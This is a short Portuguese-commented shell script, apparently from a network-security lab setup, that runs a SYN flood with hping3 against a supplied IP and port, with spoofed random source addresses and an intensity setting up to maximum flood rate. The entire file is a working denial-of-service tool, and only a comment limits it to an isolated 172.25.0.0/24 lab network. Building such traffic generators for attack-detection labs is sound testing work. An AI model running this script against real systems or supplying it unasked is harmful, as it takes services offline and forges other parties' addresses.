#!/bin/sh
# Gera SYNs ao alvo de laboratório; a duração e intensidade controlam a carga.
# attack_syn.sh - SYN Flood (hping3) contra o alvo do laboratorio.
#
# Uso:
#   attack_syn.sh <alvo_ip> <duracao_segundos> [intensidade]
#
# intensidade (opcional, padrao "flood"):
#   flood        -> hping3 --flood (maxima taxa possivel, sem --faster/-i)
#   fast         -> hping3 --faster (taxa alta, porem controlada)
#   <numero>     -> pacotes por segundo aproximados, convertido para o
#                   intervalo "-i u<microssegundos>" do hping3
#
# Exclusivo para o ambiente isolado de laboratorio (rede 172.25.0.0/24).
set -eu

ALVO_IP="${1:?Uso: attack_syn.sh <alvo_ip> <duracao_segundos> [intensidade]}"
DURACAO="${2:?Uso: attack_syn.sh <alvo_ip> <duracao_segundos> [intensidade]}"
INTENSIDADE="${3:-flood}"
PORTA="${PORTA_ALVO:-80}"

case "$DURACAO" in
    ''|*[!0-9]*) echo "Erro: duracao_segundos deve ser um inteiro positivo" >&2; exit 2 ;;
esac

case "$INTENSIDADE" in
    flood)
        RATE_FLAGS="--flood"
        ;;
    fast)
        RATE_FLAGS="--faster"
        ;;
    ''|*[!0-9]*)
        echo "Erro: intensidade deve ser 'flood', 'fast' ou um numero de pacotes/s" >&2
        exit 2
        ;;
    *)
        # Converte pacotes/s em intervalo de microssegundos entre pacotes.
        INTERVALO_US=$((1000000 / INTENSIDADE))
        [ "$INTERVALO_US" -lt 1 ] && INTERVALO_US=1
        RATE_FLAGS="-i u${INTERVALO_US}"
        ;;
esac

echo "[attack_syn] alvo=${ALVO_IP}:${PORTA} duracao=${DURACAO}s intensidade=${INTENSIDADE}"

# --rand-source: forja IPs de origem para simular multiplas vitimas distintas
# tentando abrir conexao (necessario cap_add NET_RAW no docker-compose.yml).
# timeout garante o encerramento automatico mesmo se o hping3 travar.
timeout --signal=INT "${DURACAO}" \
    hping3 -S -p "${PORTA}" ${RATE_FLAGS} --rand-source "${ALVO_IP}" \
    || true

echo "[attack_syn] finalizado"
